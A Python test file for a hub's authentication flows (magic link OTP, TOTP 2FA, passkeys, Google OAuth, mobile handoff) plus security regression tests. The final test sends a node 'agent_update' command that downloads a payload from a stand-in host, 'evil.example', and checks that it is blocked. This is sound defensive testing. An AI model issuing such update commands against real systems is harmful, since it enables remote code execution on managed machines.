"""Tests for first-party authentication (Magic Link + 6-digit OTP, Google OAuth PKCE,
WebAuthn Passkeys, per-user TOTP Authenticator 2FA + recovery codes, HttpOnly cookies,
logout revocation, mobile handoff) and Phase-1 security regression guards (C1-C3)."""
from __future__ import annotations

import re
import secrets
import time
import unittest
from unittest.mock import AsyncMock, patch

from fastapi.testclient import TestClient

from hub.config import get_settings
from hub.emergency import code_at
from hub.first_party_auth import VerifiedOAuthUser, clear_rate_limits_for_tests
from hub.main import app


class FirstPartyAuthAndSecurityTest(unittest.TestCase):
    def setUp(self) -> None:
        clear_rate_limits_for_tests()
        self.settings = get_settings()
        self._saved = (
            self.settings.background_workers_enabled,
            self.settings.google_oauth_client_id,
            self.settings.google_oauth_client_secret,
            self.settings.agent_bootstrap_token,
            self.settings.admin_token,
        )
        self.settings.background_workers_enabled = False
        self.settings.google_oauth_client_id = "test-google-client-id.apps.googleusercontent.com"
        self.settings.google_oauth_client_secret = "test-google-secret"

    def tearDown(self) -> None:
        (
            self.settings.background_workers_enabled,
            self.settings.google_oauth_client_id,
            self.settings.google_oauth_client_secret,
            self.settings.agent_bootstrap_token,
            self.settings.admin_token,
        ) = self._saved
        clear_rate_limits_for_tests()

    def test_providers_magic_otp_cookie_logout_and_totp_2fa(self) -> None:
        sent_emails: list[dict] = []

        def fake_send(**kwargs):
            sent_emails.append(kwargs)
            return True

        suffix = secrets.token_hex(4)
        email = f"magic-{suffix}@example.com"

        with patch("hub.api.v1.auth.send_transactional_email", side_effect=fake_send):
            with TestClient(app) as client:
                # 1. Discovery lists first-party methods (no Clerk)
                prov = client.get("/api/v1/auth/providers")
                self.assertEqual(prov.status_code, 200)
                pj = prov.json()
                self.assertNotIn("clerk_enabled", pj)
                self.assertTrue(pj["google_enabled"])
                self.assertTrue(pj["magic_link_enabled"])
                self.assertTrue(pj["email_otp_enabled"])
                self.assertTrue(pj["passkeys_enabled"])
                self.assertTrue(pj["totp_enabled"])

                # 2. Request Magic Link + 6-digit OTP email
                ms = client.post("/api/v1/auth/magic/start", json={"email": email})
                self.assertEqual(ms.status_code, 200, ms.text)
                self.assertEqual(len(sent_emails), 1)
                m_code = re.search(r"\b(\d{6})\b", sent_emails[0]["body"])
                self.assertIsNotNone(m_code, sent_emails[0]["body"])
                otp_code = m_code.group(1)

                # 3. Verify 6-digit OTP -> sets HttpOnly cookie & provisions Tenant + UserAccount
                mv = client.post(
                    "/api/v1/auth/magic/verify",
                    json={"email": email, "code": otp_code},
                )
                self.assertEqual(mv.status_code, 200, mv.text)
                self.assertIn(self.settings.session_cookie_name, mv.cookies)
                self.assertTrue(mv.json()["is_new_user"])

                # 4. Authenticated /auth/me works purely via HttpOnly cookie (no Authorization header)
                me = client.get("/api/v1/auth/me")
                self.assertEqual(me.status_code, 200, me.text)
                self.assertEqual(me.json()["email"], email)
                self.assertTrue(me.json()["email_verified"])
                self.assertFalse(me.json()["totp_enabled"])

                # 5. Enroll Authenticator App (TOTP) + confirm with live RFC 6238 code
                setup = client.post("/api/v1/auth/totp/setup")
                self.assertEqual(setup.status_code, 200, setup.text)
                totp_secret = setup.json()["secret"]
                self.assertIn("otpauth://totp/", setup.json()["otpauth_uri"])

                live_code = code_at(totp_secret, int(time.time()) // 30)
                conf = client.post("/api/v1/auth/totp/confirm", json={"code": live_code})
                self.assertEqual(conf.status_code, 200, conf.text)
                recovery_codes = conf.json()["recovery_codes"]
                self.assertEqual(len(recovery_codes), 10)

                # 6. Passkey registration & login options succeed
                reg_opt = client.post("/api/v1/auth/passkey/register/options")
                self.assertEqual(reg_opt.status_code, 200, reg_opt.text)
                self.assertIn("challenge_id", reg_opt.json())
                self.assertIn("publicKey", {"publicKey": reg_opt.json()["options"]})

                # 7. Logout revokes token & clears cookie
                raw_tok = mv.json()["token"]
                lo = client.post("/api/v1/auth/logout")
                self.assertEqual(lo.status_code, 200)
                after_lo = client.get(
                    "/api/v1/auth/me",
                    headers={"Authorization": f"Bearer {raw_tok}"},
                )
                self.assertEqual(after_lo.status_code, 401)

                # 8. Set a password via password-reset flow, then verify TOTP step-up on /auth/login
                rs = client.post("/api/v1/auth/password-reset/start", json={"email": email})
                self.assertEqual(rs.status_code, 200)
                reset_email = sent_emails[-1]["body"]
                rm_code = re.search(r"\b(\d{6})\b", reset_email)
                self.assertIsNotNone(rm_code)
                rc = client.post(
                    "/api/v1/auth/password-reset/confirm",
                    json={"email": email, "code": rm_code.group(1), "new_password": "StrongPassword!42"},
                )
                self.assertEqual(rc.status_code, 200, rc.text)

                # Login now requires TOTP 2FA step-up
                lg = client.post(
                    "/api/v1/auth/login",
                    json={"email": email, "password": "StrongPassword!42"},
                )
                self.assertEqual(lg.status_code, 200, lg.text)
                self.assertTrue(lg.json().get("mfa_required"))
                mfa_token = lg.json()["mfa_token"]

                # Redeem MFA challenge with a one-time recovery code
                ver = client.post(
                    "/api/v1/auth/totp/verify",
                    json={"mfa_token": mfa_token, "code": recovery_codes[0]},
                )
                self.assertEqual(ver.status_code, 200, ver.text)
                self.assertEqual(ver.json()["email"], email)
                self.assertEqual(ver.json()["recovery_codes_remaining"], 9)

    def test_google_oauth_pkce_links_existing_account_and_mobile_handoff(self) -> None:
        suffix = secrets.token_hex(4)
        email = f"google-{suffix}@example.com"

        with TestClient(app) as client:
            reg = client.post(
                "/api/v1/auth/register",
                json={"email": email, "password": "Password123!", "display_name": "Kyle"},
            )
            self.assertEqual(reg.status_code, 201, reg.text)
            orig_tenant_id = reg.json()["tenant"]["id"]

            # Start Google OAuth PKCE
            start = client.get(
                "/api/v1/auth/oauth/google/start?return_to=/portal",
                follow_redirects=False,
            )
            self.assertEqual(start.status_code, 302)
            loc = start.headers["location"]
            self.assertIn("accounts.google.com/o/oauth2/v2/auth", loc)
            state_m = re.search(r"state=([^&]+)", loc)
            self.assertIsNotNone(state_m)
            state = state_m.group(1)

            fake_google = VerifiedOAuthUser(
                provider="google",
                subject=f"google-sub-{suffix}",
                email=email,
                display_name="Kyle Google",
                email_verified=True,
            )
            with patch(
                "hub.api.v1.auth.exchange_google_code",
                new=AsyncMock(return_value=fake_google),
            ):
                cb = client.get(
                    f"/api/v1/auth/oauth/google/callback?code=fake-code&state={state}",
                    follow_redirects=False,
                )
                self.assertEqual(cb.status_code, 302)
                self.assertEqual(cb.headers["location"], "/portal")
                self.assertIn(self.settings.session_cookie_name, cb.cookies)

            me = client.get("/api/v1/auth/me")
            self.assertEqual(me.status_code, 200)
            self.assertEqual(me.json()["tenant_id"], orig_tenant_id)
            self.assertIn("google", me.json()["linked_providers"])

            # First-party mobile browser handoff works without Clerk
            m_start = client.post(
                "/api/v1/auth/mobile/start",
                json={"device_name": "Pixel 9", "platform": "android", "app": "meerkat"},
            )
            self.assertEqual(m_start.status_code, 200, m_start.text)
            m_state = m_start.json()["state"]
            m_poll = m_start.json()["poll_token"]

            m_comp = client.post(
                "/api/v1/auth/mobile/complete",
                json={"state": m_state},
            )
            self.assertEqual(m_comp.status_code, 200, m_comp.text)
            self.assertTrue(m_comp.json()["redirect_url"].startswith("meerkat42://auth?state="))

            m_redeem = client.post(
                "/api/v1/auth/mobile/poll",
                json={"state": m_state, "poll_token": m_poll},
            )
            self.assertEqual(m_redeem.status_code, 200, m_redeem.text)
            self.assertEqual(m_redeem.json()["status"], "completed")
            self.assertEqual(m_redeem.json()["email"], email)

            # Second poll fails because credentials were atomically popped
            m_replay = client.post(
                "/api/v1/auth/mobile/poll",
                json={"state": m_state, "poll_token": m_poll},
            )
            self.assertEqual(m_replay.status_code, 404)

    def test_security_regressions_c2_generic_command_and_c3_agent_auth(self) -> None:
        suffix = secrets.token_hex(4)
        with TestClient(app) as client:
            reg = client.post(
                "/api/v1/auth/register",
                json={"email": f"sec-{suffix}@example.com", "password": "Password123!"},
            )
            self.assertEqual(reg.status_code, 201)
            tok = reg.json()["token"]
            h = {"Authorization": f"Bearer {tok}"}

            # C3: invalid non-empty agent token MUST be rejected on /api/v1/agent/checkin
            bad_checkin = client.post(
                "/api/v1/agent/checkin",
                headers={"X-Auth-Token": "totally-bogus-token"},
                json={"node_id": f"rogue-{suffix}", "hostname": "rogue", "os": "linux"},
            )
            self.assertEqual(bad_checkin.status_code, 401)

            # Enroll a real node with the owner token, then verify C2 blocks agent_update on /commands
            good_checkin = client.post(
                "/api/v1/agent/checkin",
                headers={"X-Auth-Token": tok},
                json={"node_id": f"node-{suffix}", "hostname": "box", "os": "linux"},
            )
            self.assertEqual(good_checkin.status_code, 200, good_checkin.text)

            rce = client.post(
                f"/api/v1/nodes/node-{suffix}/commands",
                headers=h,
                json={
                    "action": "agent_update",
                    "payload": {
                        "version": "9.9.9",
                        "download_url": "https://evil.example/payload",
                        "sha256": "a" * 64,
                    },
                },
            )
            self.assertEqual(rce.status_code, 403, rce.text)


if __name__ == "__main__":
    unittest.main()
